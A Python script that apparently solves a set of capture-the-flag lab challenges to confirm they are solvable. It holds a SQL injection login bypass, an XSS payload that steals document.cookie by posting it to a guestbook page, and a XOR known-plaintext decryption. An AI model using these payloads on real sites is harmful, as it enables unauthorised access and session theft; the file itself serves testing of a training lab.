"""SPOILERS: solves each challenge, to prove that it can be solved."""

import re
import time
import urllib.parse
import urllib.request


class Site:
    """An instance, reached by address; host selects it when behind Traefik."""

    def __init__(self, url: str, host: str | None = None) -> None:
        self.url, self.headers = url, {"Host": host} if host else {}

    def open(self, path: str = "/", /, **form: str) -> str:
        data = urllib.parse.urlencode(form).encode() if form else None
        request = urllib.request.Request(self.url + path, data, self.headers)
        with urllib.request.urlopen(request, timeout=10) as response:
            return response.read().decode()


def find_flag(text: str) -> str | None:
    match = re.search(r"CTF\{[0-9a-f]+\}", text)
    return match and match.group()


def web_sqli(site: Site) -> str | None:
    return find_flag(site.open(username="admin' -- ", password="x"))


def web_xss(site: Site) -> str | None:
    script = (
        "<script>fetch('/guestbook',{method:'POST',"
        "body:'message='+encodeURIComponent(document.cookie)})</script>"
    )
    site.open("/report", path="/?q=" + urllib.parse.quote(script))
    for _ in range(20):
        time.sleep(0.5)
        if flag := find_flag(site.open("/guestbook")):
            return flag
    return None


def crypto_basic(site: Site) -> str | None:
    ciphertext = bytes.fromhex(re.search(r'"ciphertext">([0-9a-f]+)<', site.open()).group(1))
    key = bytes(c ^ p for c, p in zip(ciphertext, b"Dear "))
    return find_flag(bytes(c ^ key[i % 5] for i, c in enumerate(ciphertext)).decode())


SOLVERS = {"web-sqli": web_sqli, "web-xss": web_xss, "crypto-basic": crypto_basic}
